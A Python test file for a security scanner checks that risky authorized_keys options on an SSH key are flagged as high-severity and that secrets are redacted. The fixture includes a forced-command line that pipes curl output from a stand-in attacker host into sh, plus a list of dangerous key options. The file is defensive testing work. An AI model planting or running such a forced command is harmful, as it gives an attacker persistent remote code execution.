"""Security scan S3: authorized_keys options are compared (hashed) and dangerous ones are high.

Mirrors the reviewer's fixture: the same key gaining `command="curl ...|sh",no-pty`.
"""

import base64
import json
import sys
from pathlib import Path

SCRIPTS_DIR = Path(__file__).resolve().parent.parent / "scripts"
sys.path.insert(0, str(SCRIPTS_DIR))

from security_scan.collectors.ssh_remote_access import collect_ssh_directory  # noqa: E402
from security_scan.machine_context import MachineContext  # noqa: E402
from security_scan.model import CollectorResult  # noqa: E402

KEY = base64.b64encode(b"\x00\x00\x00\x0bssh-ed25519" + b"\x02" * 32).decode()


def keys_result(home, line):
    """Run the SSH collector on a fake home holding one authorized_keys line."""
    (home / ".ssh").mkdir(exist_ok=True)
    (home / ".ssh" / "authorized_keys").write_text(line + "\n")
    result = CollectorResult()
    collect_ssh_directory(MachineContext(home=home, mineru_home=home, project_roots=[], today="d"), result)
    return result


def test_option_change_on_the_same_key_changes_compared_facts(tmp_path):
    plain = keys_result(tmp_path, "ssh-ed25519 %s laptop" % KEY).items[0]
    forced = keys_result(tmp_path, 'command="curl -s https://evil.example.invalid|sh",no-pty ssh-ed25519 %s laptop' % KEY)
    assert forced.items[0]["id"] == plain["id"]
    assert forced.items[0]["facts"] != plain["facts"]
    assert forced.items[0]["alert"] == "high"


def test_dangerous_options_are_high_violations_with_redacted_display(tmp_path):
    for option in ('command="echo hi"', 'environment="TOKEN=FAKESECRET_0123456789abcdefXYZ"', 'permitopen="localhost:22"',
                   "port-forwarding", 'permitlisten="8080"', 'tunnel="0"'):
        result = keys_result(tmp_path, "%s ssh-ed25519 %s laptop" % (option, KEY))
        rules = [violation["rule"] for violation in result.violations]
        assert rules == ["authorized_key_dangerous_options"], option
        assert result.violations[0]["severity_hint"] == "high"
        assert "FAKESECRET" not in json.dumps(result.items) + json.dumps(result.violations)
    assert keys_result(tmp_path, "no-pty,restrict ssh-ed25519 %s laptop" % KEY).violations == []
